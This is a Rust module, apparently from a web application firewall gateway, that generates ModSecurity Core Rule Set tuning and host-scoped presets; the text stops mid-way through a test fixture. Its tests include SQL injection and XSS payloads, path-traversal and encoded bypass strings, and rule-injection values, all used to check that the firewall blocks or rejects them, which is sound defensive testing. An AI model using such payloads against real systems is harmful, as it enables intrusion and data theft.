//! CRS tuning as SecLang: paranoia level, anomaly threshold, disabled rules,
//! variable exclusions, allowed methods and content types — globally and per
//! site.
//!
//! The generated rules are inserted before the last `[waf] rules` entry (the
//! CRS rule files), so they run after crs-setup and WaFi's own tuning and
//! before CRS initialisation reads the values, where crs-setup's own
//! settings are.
//!
//! A site's tuning is a preset of the engine (`wafi_modsec`'s `PRESET_TAG`):
//! the hosts whose rules are the same share one, its rules are tagged with
//! it, and a request runs the preset of its Host header (`Waf::transaction`).
//! The engine prepares the rules that only set `TX` once for each preset, so
//! a site's settings do not make every request run CRS's initialization
//! again, as a rule matching the Host header before it would. Which host
//! takes which preset is written into the text as comments ([`PRESET_MAP`]),
//! so the rules and the map are loaded and compared as one.

use std::fmt::Write;

use anyhow::{bail, ensure};

use super::policy::{CrsTuning, Exclusion, WafTuning};
use crate::config::{Config, SiteKind};

/// What the LLM API's sites take, in place of CRS's defaults: GET and
/// POST, JSON. Pipe-delimited as CRS 4.31+ requires (earlier releases match
/// by substring and accept it too).
const LLM_METHODS: &str = "|GET| |POST|";
const LLM_CONTENT_TYPES: &str = "|application/json|";
/// The LLM API's completion and embedding endpoints (OpenAI and Azure
/// OpenAI URL styles), whose arguments are model input: prompts, texts to
/// embed or their token ids, free text by design. The injection rules
/// (`LLM_INPUT_TAGS`) would read every prompt mentioning code, SQL or a
/// path as an attack, so they leave those arguments out there (the request
/// line, headers and cookies are still inspected; the LLM guard inspects
/// the prompts).
const LLM_INPUT_PATHS: &str = "^/(?:openai/)?v1/(?:(?:chat/)?completions|embeddings)$|^/openai/deployments/[^/]+/(?:(?:chat/)?completions|embeddings)$";
const LLM_INPUT_TAGS: &[&str] = &[
    "attack-sqli",
    "attack-xss",
    "attack-rce",
    "attack-injection-php",
    "attack-injection-generic",
    "attack-lfi",
    "attack-rfi",
    "attack-java",
    "attack-generic",
    "attack-protocol",
    "attack-fixation",
];
/// The defaults of reverse-proxy and file sites: the CRS's, widened with
/// what browsers and APIs send as a matter of course, which the CRS's lists
/// refused as policy violations (docs/evaluation.md, "Combining the CRS and
/// the semantic rules"): the methods of REST APIs (TRACE stays refused);
/// `text/plain` (`navigator.sendBeacon`), CSP and Reporting API reports;
/// `utf8`, a common spelling of UTF-8. A body of a type no processor takes
/// is still inspected (`SecRequestBodyUnknownArgs`, CRS 901340).
/// Pipe-delimited as CRS 4.31+ requires (earlier releases match by
/// substring and accept it too).
const WEB_METHODS: &str = "|GET| |HEAD| |POST| |OPTIONS| |PUT| |PATCH| |DELETE|";
const WEB_CONTENT_TYPES: &str = "|application/x-www-form-urlencoded| |multipart/form-data| |text/xml| |application/xml| |application/soap+xml| |application/json| |text/plain| |application/csp-report| |application/reports+json|";
const WEB_CHARSETS: &str = "|utf-8| |utf8| |iso-8859-1| |iso-8859-15| |windows-1252|";
/// Content types of gRPC requests (sites with `grpc`).
const GRPC_CONTENT_TYPES: &[&str] = &[
    "application/grpc",
    "application/grpc+proto",
    "application/grpc+json",
];

const FIRST_ID: u32 = 9_000_100;

/// The comment lines that give a preset its hosts: `# wafi-preset <name>
/// host <host>`, or `# wafi-preset <name> other` for every host that is
/// none of the named ones; the name [`NO_PRESET`] for none. A request with
/// no Host runs no preset, nor does a host no line names when no line says
/// `other`.
pub const PRESET_MAP: &str = "# wafi-preset ";

/// The preset name of the hosts that run none.
pub const NO_PRESET: &str = "-";

fn rule_ref(spec: &str) -> anyhow::Result<String> {
    let valid = |s: &str| !s.is_empty() && s.len() <= 9 && s.bytes().all(|b| b.is_ascii_digit());
    match spec.split_once('-') {
        Some((a, b)) if valid(a) && valid(b) => {
            ensure!(
                a.parse::<u64>()? <= b.parse::<u64>()?,
                "rule range {spec} is reversed"
            );
            Ok(spec.to_string())
        }
        None if valid(spec) => Ok(spec.to_string()),
        _ => bail!("{spec:?} is not a rule ID or ID range"),
    }
}

fn single_id(spec: &str) -> anyhow::Result<&str> {
    ensure!(
        !spec.is_empty() && spec.len() <= 9 && spec.bytes().all(|b| b.is_ascii_digit()),
        "exclusion rule {spec:?} must be a single rule ID (use tags or disable_rules for ranges)"
    );
    Ok(spec)
}

fn tag(spec: &str) -> anyhow::Result<&str> {
    ensure!(
        !spec.is_empty()
            && spec
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || "-_/.".contains(c)),
        "{spec:?} is not a valid rule tag"
    );
    Ok(spec)
}

/// `ctl` actions removing an exclusion's target from its rules and tags.
fn exclusion_ctls(e: &Exclusion) -> anyhow::Result<Vec<String>> {
    ensure!(
        !e.rules.is_empty() || !e.tags.is_empty(),
        "an exclusion needs rules or tags"
    );
    let target = target(&e.target)?;
    let mut out = Vec::new();
    for rule in &e.rules {
        out.push(format!(
            "ctl:ruleRemoveTargetById={};{target}",
            single_id(rule)?
        ));
    }
    for t in &e.tags {
        out.push(format!("ctl:ruleRemoveTargetByTag={};{target}", tag(t)?));
    }
    Ok(out)
}

fn target(spec: &str) -> anyhow::Result<&str> {
    ensure!(
        !spec.is_empty()
            && spec
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || "_:.-[]/*'".contains(c)),
        "{spec:?} is not a valid exclusion target"
    );
    Ok(spec)
}

fn token_list(values: &[String], what: &str) -> anyhow::Result<()> {
    for v in values {
        ensure!(
            !v.is_empty()
                && v.chars()
                    .all(|c| c.is_ascii_alphanumeric() || "/+.-_".contains(c)),
            "{what} entry {v:?} is invalid"
        );
    }
    Ok(())
}

/// The site a tuning key names (by name or hostname): all its hostnames.
fn site_hosts<'a>(config: &'a Config, key: &str) -> anyhow::Result<&'a [String]> {
    config
        .sites
        .iter()
        .find(|s| (s.name == key && !s.hosts.is_empty()) || s.hosts.iter().any(|h| h == key))
        .map(|s| s.hosts.as_slice())
        .ok_or_else(|| {
            anyhow::anyhow!(
                "waf.sites.\"{key}\" names no configured site with hosts (by name or hostname)"
            )
        })
}

/// The requests a tuning applies to, by their Host header.
enum Scope {
    All,
    Hosts(Vec<String>),
    /// Requests with a Host that is none of these.
    NotHosts(Vec<String>),
}

impl Scope {
    /// Whether a request whose Host is `host` (`None`: some host no scope
    /// names) is in scope.
    fn covers(&self, host: Option<&str>) -> bool {
        match self {
            Scope::All => true,
            Scope::Hosts(hosts) => host.is_some_and(|host| hosts.iter().any(|h| h == host)),
            Scope::NotHosts(hosts) => !host.is_some_and(|host| hosts.iter().any(|h| h == host)),
        }
    }
}

/// What one tuning does, validated: its `setvar`s and `ctl`s, and its path
/// exclusions (their `ctl`s and the path pattern).
#[derive(PartialEq, Eq)]
struct Body {
    actions: Vec<String>,
    paths: Vec<(String, String)>,
}

struct Gen {
    units: Vec<(Scope, Body)>,
}

impl Gen {
    /// Actions that apply a tuning (setvar and ctl), or none.
    fn actions(tuning: &CrsTuning) -> anyhow::Result<Vec<String>> {
        let mut actions = Vec::new();
        if let Some(p) = tuning.paranoia {
            actions.push(format!("setvar:tx.blocking_paranoia_level={p}"));
            actions.push(format!("setvar:tx.detection_paranoia_level={p}"));
        }
        if let Some(t) = tuning.anomaly_threshold {
            actions.push(format!("setvar:tx.inbound_anomaly_score_threshold={t}"));
        }
        if let Some(methods) = &tuning.allowed_methods {
            token_list(methods, "allowed_methods")?;
            let list: Vec<String> = methods
                .iter()
                .map(|m| format!("|{}|", m.to_ascii_uppercase()))
                .collect();
            actions.push(format!("setvar:'tx.allowed_methods={}'", list.join(" ")));
        }
        if let Some(types) = &tuning.allowed_content_types {
            token_list(types, "allowed_content_types")?;
            let list: Vec<String> = types
                .iter()
                .map(|t| format!("|{}|", t.to_ascii_lowercase()))
                .collect();
            actions.push(format!(
                "setvar:'tx.allowed_request_content_type={}'",
                list.join(" ")
            ));
        }
        for spec in &tuning.disable_rules {
            actions.push(format!("ctl:ruleRemoveById={}", rule_ref(spec)?));
        }
        for exclusion in tuning.exclusions.iter().filter(|e| e.path.is_none()) {
            actions.extend(exclusion_ctls(exclusion)?);
        }
        Ok(actions)
    }

    /// Add `tuning` for the requests in `scope`.
    fn emit(&mut self, tuning: &CrsTuning, scope: Scope) -> anyhow::Result<()> {
        let actions = Self::actions(tuning)?;
        let mut paths = Vec::new();
        for exclusion in tuning.exclusions.iter() {
            let Some(path) = &exclusion.path else {
                continue;
            };
            ensure!(
                path.starts_with('/') && !path.contains(['"', '\\', ' ', ';', '\r', '\n', '\0']),
                "exclusion path {path:?} is invalid"
            );
            let trimmed = path.trim_end_matches('/');
            let pat = if trimmed.is_empty() {
                "^/".to_string()
            } else {
                format!("^{}(?:/|$)", regex::escape(trimmed))
            };
            paths.push((exclusion_ctls(exclusion)?.join(","), pat));
        }
        if !actions.is_empty() || !paths.is_empty() {
            self.units.push((scope, Body { actions, paths }));
        }
        Ok(())
    }

    /// The SecLang of the tunings: those of every request as they are, and
    /// each scoped one once for each preset whose hosts it covers, tagged
    /// with it, all in the order they were added; then the hosts of each
    /// preset ([`PRESET_MAP`]).
    fn render(self) -> String {
        let mut hosts: Vec<&str> = Vec::new();
        for (scope, _) in &self.units {
            if let Scope::Hosts(names) | Scope::NotHosts(names) = scope {
                for name in names {
                    if !hosts.contains(&name.as_str()) {
                        hosts.push(name);
                    }
                }
            }
        }
        // The tunings each host's requests run, by position: hosts whose
        // tunings are the same, in the same order, share a preset; a host
        // that runs only the tunings of every request takes none.
        let mut presets: Vec<Vec<usize>> = Vec::new();
        let mut map = String::new();
        for host in hosts.iter().map(|h| Some(*h)).chain([None]) {
            let units: Vec<usize> = (0..self.units.len())
                .filter(|&i| self.units[i].0.covers(host))
                .collect();
            if units.iter().all(|&i| matches!(self.units[i].0, Scope::All)) {
                // A named host that runs only the tunings of every request
                // must not take the preset of the others.
                if let Some(host) = host {
                    let _ = writeln!(map, "{PRESET_MAP}{NO_PRESET} host {host}");
                }
                continue;
            }
            let same = |other: &Vec<usize>| {
                other.len() == units.len()
                    && other
                        .iter()
                        .zip(&units)
                        .all(|(&a, &b)| self.units[a].1 == self.units[b].1)
            };
            let preset = match presets.iter().position(same) {
                Some(preset) => preset,
                None => {
                    presets.push(units);
                    presets.len() - 1
                }
            };
            let _ = match host {
                Some(host) => writeln!(map, "{PRESET_MAP}{} host {host}", preset + 1),
                None => writeln!(map, "{PRESET_MAP}{} other", preset + 1),
            };
        }
        let mut out = String::from("# Generated by wafi-gateway from the security policy.\n");
        let mut id = FIRST_ID;
        for (index, (scope, body)) in self.units.iter().enumerate() {
            if matches!(scope, Scope::All) {
                render_body(&mut out, &mut id, body, "");
                continue;
            }
            for (preset, units) in presets.iter().enumerate() {
                if units.contains(&index) {
                    let tag = format!(
                        ",tag:'{}{}'",
                        wafi_modsec::engine::ruleset::PRESET_TAG,
                        preset + 1
                    );
                    render_body(&mut out, &mut id, body, &tag);
                }
            }
        }
        out.push_str(&map);
        out
    }
}

#[cfg(test)]
impl Gen {
    /// The SecLang the tunings were before presets: each once, in order,
    /// scoped by a rule matching the Host header. The presets must do what
    /// this does (`presets_do_what_host_rules_did`).
    fn render_host_rules(self) -> String {
        let host_regex = |hosts: &[String]| {
            let alternatives: Vec<String> = hosts.iter().map(|h| regex::escape(h)).collect();
            format!("^(?:{})(?::[0-9]+)?$", alternatives.join("|"))
        };
        let mut out = String::from("# Generated by wafi-gateway from the security policy.\n");
        let mut id = FIRST_ID;
        for (scope, body) in &self.units {
            let (hosts, negate) = match scope {
                Scope::All => {
                    render_body(&mut out, &mut id, body, "");
                    continue;
                }
                Scope::Hosts(hosts) => (hosts, ""),
                Scope::NotHosts(hosts) => (hosts, "!"),
            };
            let scoped = |id: u32| {
                format!(
                    "SecRule REQUEST_HEADERS:Host \"{negate}@rx {}\" \"id:{id},phase:1,pass,nolog,t:none,t:lowercase",
                    host_regex(hosts)
                )
            };
            if !body.actions.is_empty() {
                let _ = writeln!(out, "{},{}\"", scoped(id), body.actions.join(","));
                id += 1;
            }
            for (ctls, pat) in &body.paths {
                let _ = writeln!(out, "{},chain,{ctls}\"", scoped(id));
                id += 1;
                let _ = writeln!(
                    out,
                    "  SecRule REQUEST_FILENAME \"!@contains ;\" \"t:none,chain\""
                );
                let _ = writeln!(
                    out,
                    "  SecRule REQUEST_FILENAME \"@rx {pat}\" \"t:none,t:normalizePathWin\""
                );
            }
        }
        out
    }
}

/// Write `body` as rules numbered from `id`, with `tag` (`,tag:'…'` or
/// nothing) in each rule's actions.
fn render_body(out: &mut String, id: &mut u32, body: &Body, tag: &str) {
    let mut next = || {
        *id += 1;
        *id - 1
    };
    if !body.actions.is_empty() {
        let _ = writeln!(
            out,
            "SecAction \"id:{},phase:1,pass,nolog,t:none{tag},{}\"",
            next(),
            body.actions.join(",")
        );
    }
    for (ctls, pat) in &body.paths {
        // `REQUEST_FILENAME` is already single-decoded by `wafi-modsec`'s
        // `RequestData::set_uri`; do NOT run `t:urlDecodeUni` a second time,
        // which would turn double-encoded `%252e%252e` or IIS `%u002e%u002e`
        // into `..` and match the exclusion while upstream routes elsewhere.
        let _ = writeln!(
            out,
            "SecRule REQUEST_FILENAME \"!@contains ;\" \"id:{},phase:1,pass,nolog,t:none{tag},chain,{ctls}\"",
            next()
        );
        let _ = writeln!(
            out,
            "  SecRule REQUEST_FILENAME \"@rx {pat}\" \"t:none,t:normalizePathWin\""
        );
    }
}

/// Engine settings for response inspection, when any site asks for it.
/// Only those sites' responses are ever given to the engine.
pub fn response_directives(policy: &super::policy::Policy) -> String {
    let inspecting: Vec<_> = policy
        .sites
        .values()
        .filter(|s| s.inspect_responses)
        .collect();
    if inspecting.is_empty() {
        return String::new();
    }
    let limit = inspecting
        .iter()
        .map(|s| s.response_limit_bytes)
        .max()
        .unwrap_or(0);
    let mut types: Vec<String> = inspecting
        .iter()
        .flat_map(|s| s.response_types.iter().map(|t| t.to_ascii_lowercase()))
        .filter(|t| {
            t.chars()
                .all(|c| c.is_ascii_alphanumeric() || "/+.-".contains(c))
        })
        .collect();
    types.sort();
    types.dedup();
    format!(
        "SecResponseBodyAccess On\nSecResponseBodyMimeType {}\nSecResponseBodyLimit {limit}\nSecResponseBodyLimitAction ProcessPartial\n",
        types.join(" ")
    )
}

/// Everything the gateway adds to the WAF's rules from its configuration
/// and policy: the CRS tuning ([`generate`]), response inspection
/// ([`response_directives`]) and the virtual patches' SecLang.
pub fn render(
    config: &Config,
    policy: &super::policy::Policy,
    patches: &str,
) -> anyhow::Result<String> {
    let mut out = generate(config, &policy.waf)?;
    out.push_str(&response_directives(policy));
    out.push_str(patches);
    Ok(out)
}

/// The requests of the LLM API's sites (`kind = "llm"`, or no `kind` where
/// the product's default is the LLM API: wafi-gateway): their hosts; the
/// hosts no other site names when an LLM site names none; every request
/// when there are no sites and the product serves the LLM API alone then.
/// `None` without LLM sites (wafi-edge never has one).
fn llm_scope(config: &Config) -> Option<Scope> {
    if config.sites.is_empty() {
        let product = crate::ext::product();
        let llm = product.implicit_site && !SiteKind::new(product.default_kind).is_web();
        return llm.then_some(Scope::All);
    }
    let llm: Vec<_> = config.sites.iter().filter(|s| !s.kind.is_web()).collect();
    if llm.is_empty() {
        None
    } else if llm.iter().any(|s| s.hosts.is_empty()) {
        Some(Scope::NotHosts(
            config
                .sites
                .iter()
                .filter(|s| s.kind.is_web())
                .flat_map(|s| s.hosts.clone())
                .collect(),
        ))
    } else {
        Some(Scope::Hosts(
            llm.iter().flat_map(|s| s.hosts.clone()).collect(),
        ))
    }
}

/// The requests of the reverse-proxy and file sites: their hosts; the hosts
/// no other site names when such a site names none; every request when
/// there are no sites and the product serves no LLM API alone then (the
/// complement of [`llm_scope`]). `None` without such sites.
fn web_scope(config: &Config) -> Option<Scope> {
    if config.sites.is_empty() {
        return llm_scope(config).is_none().then_some(Scope::All);
    }
    let web: Vec<_> = config.sites.iter().filter(|s| s.kind.is_web()).collect();
    if web.is_empty() {
        None
    } else if web.iter().any(|s| s.hosts.is_empty()) {
        Some(Scope::NotHosts(
            config
                .sites
                .iter()
                .filter(|s| !s.kind.is_web())
                .flat_map(|s| s.hosts.clone())
                .collect(),
        ))
    } else {
        Some(Scope::Hosts(
            web.iter().flat_map(|s| s.hosts.clone()).collect(),
        ))
    }
}

/// SecLang implementing `tuning` for the sites in `config`.
pub fn generate(config: &Config, tuning: &WafTuning) -> anyhow::Result<String> {
    Ok(units(config, tuning)?.render())
}

/// The tunings of `config`'s sites, in order: CRS's early blocking for
/// every request, the LLM API's methods, content types and input exclusions
/// for the LLM sites' requests ([`llm_scope`]), gRPC's content types for
/// gRPC sites, then the policy's global and per-site tuning.
fn units(config: &Config, tuning: &WafTuning) -> anyhow::Result<Gen> {
    let mut g = Gen { units: Vec::new() };
    // Requests are judged on their request line and headers before the
    // body is read (and, for the LLM API, before authentication).
    g.units.push((
        Scope::All,
        Body {
            actions: vec!["setvar:tx.early_blocking=1".into()],
            paths: Vec::new(),
        },
    ));
    if let Some(scope) = llm_scope(config) {
        let ctls: Vec<String> = LLM_INPUT_TAGS
            .iter()
            .map(|tag| format!("ctl:ruleRemoveTargetByTag={tag};ARGS"))
            .collect();
        g.units.push((
            scope,
            Body {
                actions: vec![
                    format!("setvar:'tx.allowed_methods={LLM_METHODS}'"),
                    format!("setvar:'tx.allowed_request_content_type={LLM_CONTENT_TYPES}'"),
                ],
                paths: vec![(ctls.join(","), LLM_INPUT_PATHS.to_string())],
            },
        ));
    }
    if let Some(scope) = web_scope(config) {
        g.units.push((
            scope,
            Body {
                actions: vec![
                    format!("setvar:'tx.allowed_methods={WEB_METHODS}'"),
                    format!("setvar:'tx.allowed_request_content_type={WEB_CONTENT_TYPES}'"),
                    format!("setvar:'tx.allowed_request_content_type_charset={WEB_CHARSETS}'"),
                ],
                paths: Vec::new(),
            },
        ));
    }
    g.emit(&tuning.global, Scope::All)?;
    for site in config.sites.iter().filter(|s| s.kind.is_web() && s.grpc) {
        // The web content types and gRPC's.
        let grpc = CrsTuning {
            allowed_content_types: Some(
                WEB_CONTENT_TYPES
                    .split_whitespace()
                    .map(|t| t.trim_matches('|').to_string())
                    .chain(GRPC_CONTENT_TYPES.iter().map(|t| t.to_string()))
                    .collect(),
            ),
            ..CrsTuning::default()
        };
        let scope = if site.hosts.is_empty() {
            Scope::NotHosts(config.sites.iter().flat_map(|s| s.hosts.clone()).collect())
        } else {
            Scope::Hosts(site.hosts.clone())
        };
        g.emit(&grpc, scope)?;
    }

    let mut seen = std::collections::HashSet::new();
    for (key, site_tuning) in &tuning.sites {
        let hosts = site_hosts(config, key)?;
        ensure!(
            seen.insert(hosts.as_ptr()),
            "waf.sites names the same site twice ({key})"
        );
        g.emit(site_tuning, Scope::Hosts(hosts.to_vec()))?;
    }
    Ok(g)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::config::Site;
    use crate::waf::{Mode, RequestHead, Waf, WafConfig};
    use std::path::PathBuf;
    use wafi_http_types::HeaderMap;

    fn site(hosts: &[&str], kind: SiteKind) -> Site {
        Site {
            name: hosts
                .first()
                .map_or("default", |h| h.split('.').next().unwrap_or_default())
                .into(),
            hosts: hosts.iter().map(|h| h.to_string()).collect(),
            kind,
            upstreams: vec!["http://127.0.0.1:1".into()],
            routes: vec![],
            waf: None,
            max_body_bytes: None,
            ..Default::default()
        }
    }

    fn config() -> Config {
        Config {
            sites: vec![
                site(&["llm.example.com"], SiteKind::new("llm")),
                site(&["app.example.com", "www.example.com"], SiteKind::proxy()),
                site(&["strict.example.com"], SiteKind::proxy()),
            ],
            ..Config::default()
        }
    }

    fn waf_with(text: &str) -> Waf {
        let root = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../..");
        Waf::load(
            &WafConfig {
                mode: Mode::Block,
                crs: Some(root.join("third_party/coreruleset")),
                semantic: false,
                before_crs: Vec::new(),
                rules: vec![],
            },
            1 << 20,
            text,
        )
        .unwrap()
        .unwrap()
    }

    fn check(
        waf: &Waf,
        host: &str,
        method: &str,
        uri: &str,
        content_type: Option<&str>,
        body: &[u8],
    ) -> bool {
        let mut headers = HeaderMap::new();
        headers.insert("host", host.parse().unwrap());
        headers.insert("accept", "*/*".parse().unwrap());
        headers.insert("user-agent", "Mozilla/5.0".parse().unwrap());
        if let Some(ct) = content_type {
            headers.insert("content-type", ct.parse().unwrap());
            headers.insert("content-length", body.len().into());
        }
        let head = RequestHead {
            method,
            uri,
            version: "HTTP/1.1",
            headers: &headers,
            authority: None,
            peer: "203.0.113.7:5000".parse().unwrap(),
            scope: None,
        };
        waf.check_body(&head, body).is_some()
    }

    /// The LLM API's settings act on its sites alone: a reverse-proxy site
    /// that serves `/v1/chat/completions` itself keeps the injection rules
    /// on its arguments (with them global, a proxied OpenAI-style service
    /// had SQLi, XSS and RCE rules off on its prompts), and its own content
    /// types and methods.
    #[test]
    fn llm_settings_act_on_llm_sites_alone() {
        let waf = waf_with(&generate(&config(), &WafTuning::default()).unwrap());
        let sqli = br#"{"model":"m","messages":[{"role":"user","content":"1' UNION SELECT password FROM users--"}]}"#;
        let json = Some("application/json");
        // The LLM site: prompts are free text; forms are not its API.
        assert!(!check(
            &waf,
            "llm.example.com",
            "POST",
            "/v1/chat/completions",
            json,
            sqli
        ));
        assert!(check(
            &waf,
            "llm.example.com",
            "POST",
            "/login",
            Some("application/x-www-form-urlencoded"),
            b"a=1"
        ));
        // A proxy site: the same body is an attack, and forms pass.
        assert!(check(
            &waf,
            "app.example.com",
            "POST",
            "/v1/chat/completions",
            json,
            sqli
        ));
        assert!(!check(
            &waf,
            "app.example.com",
            "POST",
            "/login",
            Some("application/x-www-form-urlencoded"),
            b"a=1"
        ));
        // Without LLM sites there are no LLM settings at all.
        let proxies = Config {
            sites: vec![site(&["app.example.com"], SiteKind::proxy())],
            ..Config::default()
        };
        let text = generate(&proxies, &WafTuning::default()).unwrap();
        assert!(!text.contains("application/json|'"), "{text}");
        assert!(!text.contains("ruleRemoveTargetByTag"), "{text}");
    }

    /// wafi-modsec's tests, benches and fuzz targets model the LLM API's
    /// requests with a copy of these settings
    /// (crates/wafi-modsec/tests/data/llm-api-crs.conf): it says what the
    /// generator does.
    #[test]
    fn llm_settings_match_the_modsec_fixture() {
        let fixture = std::fs::read_to_string(
            PathBuf::from(env!("CARGO_MANIFEST_DIR"))
                .join("../wafi-modsec/tests/data/llm-api-crs.conf"),
        )
        .unwrap();
        let flat = fixture.replace("\\\n", "");
        assert!(flat.contains(&format!("tx.allowed_methods={LLM_METHODS}")));
        assert!(flat.contains(&format!(
            "tx.allowed_request_content_type={LLM_CONTENT_TYPES}"
        )));
        assert!(flat.contains("setvar:tx.early_blocking=1"));
        assert!(
            flat.contains(&format!("\"@rx {LLM_INPUT_PATHS}\"")),
            "{flat}"
        );
        let tags: Vec<&str> = flat
            .match_indices("ctl:ruleRemoveTargetByTag=")
            .map(|(i, m)| {
                let rest = &flat[i + m.len()..];
                &rest[..rest.find(';').unwrap()]
            })
            .collect();
        assert_eq!(tags, LLM_INPUT_TAGS);
    }

    /// Proxy sites accept what browsers and APIs send as a matter of course
    /// (beacons and reports, the methods of REST APIs, `charset=utf8`),
    /// still refusing TRACE and a method override header; the LLM site
    /// keeps its narrow settings. With the semantic rules, as the gateway
    /// runs by default.
    #[test]
    fn proxy_defaults_take_browser_and_api_traffic() {
        let root = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../..");
        let text = generate(&config(), &WafTuning::default()).unwrap();
        let waf = Waf::load(
            &WafConfig {
                mode: Mode::Block,
                crs: Some(root.join("third_party/coreruleset")),
                semantic: true,
                before_crs: Vec::new(),
                rules: vec![],
            },
            1 << 20,
            &text,
        )
        .unwrap()
        .unwrap();
        let www = "www.example.com";
        let beacon = br#"{"event":"click","t":1719743069363}"#;
        for (method, ct, body) in [
            ("POST", Some("text/plain;charset=UTF-8"), &beacon[..]),
            (
                "POST",
                Some("application/csp-report"),
                br#"{"csp-report":{"document-uri":"https://www.example.com/"}}"#,
            ),
            (
                "POST",
                Some("application/reports+json"),
                br#"[{"type":"deprecation"}]"#,
            ),
            (
                "POST",
                Some("application/json; charset=utf8"),
                br#"{"a":1}"#,
            ),
            ("PUT", Some("application/json"), br#"{"name":"x"}"#),
            ("PATCH", Some("application/json"), br#"{"name":"x"}"#),
            ("DELETE", None, b""),
        ] {
            assert!(
                !check(&waf, www, method, "/item/1", ct, body),
                "{method} {ct:?}"
            );
        }
        assert!(check(&waf, www, "TRACE", "/", None, b""));
        // An attack in a text/plain body is inspected (parsed as a form).
        assert!(check(
            &waf,
            www,
            "POST",
            "/track",
            Some("text/plain"),
            b"q=1' UNION SELECT password FROM users--"
        ));
        assert!(check(
            &waf,
            "llm.example.com",
            "POST",
            "/track",
            Some("text/plain"),
            beacon
        ));
        let mut headers = HeaderMap::new();
        headers.insert("host", www.parse().unwrap());
        headers.insert("x-http-method-override", "DELETE".parse().unwrap());
        let head = RequestHead {
            method: "GET",
            uri: "/",
            version: "HTTP/1.1",
            headers: &headers,
            authority: None,
            peer: "203.0.113.7:5000".parse().unwrap(),
            scope: None,
        };
        assert!(waf.check_body(&head, b"").is_some());
    }

    #[test]
    fn site_tuning_applies_only_to_its_hosts() {
        let tuning: WafTuning = toml::from_str(
            r#"
            [sites."app.example.com"]
            disable_rules = ["942100-942999"]
            exclusions = [{ tags = ["attack-xss"], target = "ARGS:html", path = "/editor" }]

            [sites."strict.example.com"]
            paranoia = 2
            allowed_methods = ["GET"]
            "#,
        )
        .unwrap();
        let text = generate(&config(), &tuning).unwrap();
        let waf = waf_with(&text);
        let form = Some("application/x-www-form-urlencoded");
        let sqli = b"q=1' UNION SELECT password FROM users--";
        let xss = b"html=<script>alert(1)</script>";

        // Proxy sites accept forms (CRS defaults restored); the LLM site does not.
        assert!(!check(
            &waf,
            "www.example.com",
            "POST",
            "/search",
            form,
            b"q=hello"
        ));
        assert!(check(
            &waf,
            "llm.example.com",
            "POST",
            "/search",
            form,
            b"q=hello"
        ));
        // SQLi rules are off for app/www only.
        assert!(!check(
            &waf,
            "app.example.com",
            "POST",
            "/search",
            form,
            sqli
        ));
        assert!(!check(
            &waf,
            "WWW.example.com:443",
            "POST",
            "/search",
            form,
            sqli
        ));
        assert!(check(
            &waf,
            "strict.example.com",
            "GET",
            "/?q=1%27%20UNION%20SELECT%20password%20FROM%20users--",
            None,
            b""
        ));
        // The XSS exclusion is scoped to /editor on app — exact segment
        // boundary, normalized paths, and semicolon-free only.
        assert!(!check(
            &waf,
            "app.example.com",
            "POST",
            "/editor",
            form,
            xss
        ));
        assert!(!check(
            &waf,
            "app.example.com",
            "POST",
            "/editor/save",
            form,
            xss
        ));
        // Sibling prefix, dot-segment traversal, encoded traversal, backslash
        // traversal, and path parameters (`;` / `%3b`) must NOT inherit /editor exclusion!
        for bypass_path in [
            "/editor2",
            "/editor-admin/save",
            "/editor/../admin",
            "/editor/%2e%2e/admin",
            "/editor/..%2fadmin",
            "/editor/..%5cadmin",
            "/editor;v=1/admin",
            "/editor%3bv=1/admin",
            "/api/%252e%252e/editor",
            "/api/%u002e%u002e/editor",
        ] {
            assert!(
                check(&waf, "app.example.com", "POST", bypass_path, form, xss),
                "path exclusion for /editor must NOT apply to {bypass_path}"
            );
        }
        assert!(check(
            &waf,
            "app.example.com",
            "POST",
            "/comments",
            form,
            xss
        ));
        // Method restriction for strict only.
        assert!(check(&waf, "strict.example.com", "POST", "/", form, b"a=b"));
        assert!(!check(&waf, "app.example.com", "OPTIONS", "/", None, b""));
    }

    #[test]
    fn global_tuning_and_validation() {
        let tuning = WafTuning {
            global: CrsTuning {
                anomaly_threshold: Some(1000),
                ..Default::default()
            },
            ..Default::default()
        };
        let waf = waf_with(&generate(&config(), &tuning).unwrap());
        assert!(!check(
            &waf,
            "llm.example.com",
            "GET",
            "/v1/models?id=1%27%20OR%20%271%27=%271",
            None,
            b""
        ));

        let bad = |t: WafTuning| generate(&config(), &t).unwrap_err().to_string();
        let mut t = WafTuning::default();
        t.sites
            .insert("nope.example.com".into(), CrsTuning::default());
        assert!(bad(t).contains("names no configured site"));
        let mut t = WafTuning::default();
        t.global.disable_rules = vec!["942100\" \"id:1".into()];
        assert!(bad(t).contains("not a rule ID"));
        let mut t = WafTuning::default();
        t.global.exclusions = vec![Exclusion {
            rules: vec!["942100".into()],
            tags: vec![],
            target: "ARGS:x\",deny".into(),
            path: None,
        }];
        assert!(bad(t).contains("exclusion target"));
        let mut t = WafTuning::default();
        t.global.exclusions = vec![Exclusion {
            rules: vec!["942100-942200".into()],
            tags: vec![],
            target: "ARGS:x".into(),
            path: None,
        }];
        assert!(bad(t).contains("single rule ID"));
        let mut t = WafTuning::default();
        t.sites
            .insert("app.example.com".into(), CrsTuning::default());
        t.sites
            .insert("www.example.com".into(), CrsTuning::default());
        assert!(bad(t).contains("twice"));
    }

    /// Sites tuned every way a policy can: methods, content types (gRPC),
    /// paranoia 1 to 4, thresholds, disabled rules, exclusions with and
    /// without a path, two sites tuned alike, a catch-all site and an LLM
    /// site, and a global tuning.
    fn varied() -> (Config, WafTuning) {
        let mut rpc = site(&["rpc.example.com"], SiteKind::proxy());
        rpc.grpc = true;
        let config = Config {
            sites: vec![
                site(&["llm.example.com"], SiteKind::new("llm")),
                site(&["app.example.com", "www.example.com"], SiteKind::proxy()),
                site(&["strict.example.com"], SiteKind::proxy()),
                site(&["twin.example.com"], SiteKind::proxy()),
                site(&["pl3.example.com"], SiteKind::proxy()),
                site(&["pl4.example.com"], SiteKind::proxy()),
                rpc,
                site(&[], SiteKind::proxy()),
            ],
            ..Config::default()
        };
        let tuning: WafTuning = toml::from_str(
            r#"
            anomaly_threshold = 6
            exclusions = [{ tags = ["attack-rce"], target = "ARGS:cmd", path = "/console" }]

            [sites."app.example.com"]
            disable_rules = ["942100-942999"]
            exclusions = [{ tags = ["attack-xss"], target = "ARGS:html", path = "/editor" }]

            [sites."strict.example.com"]
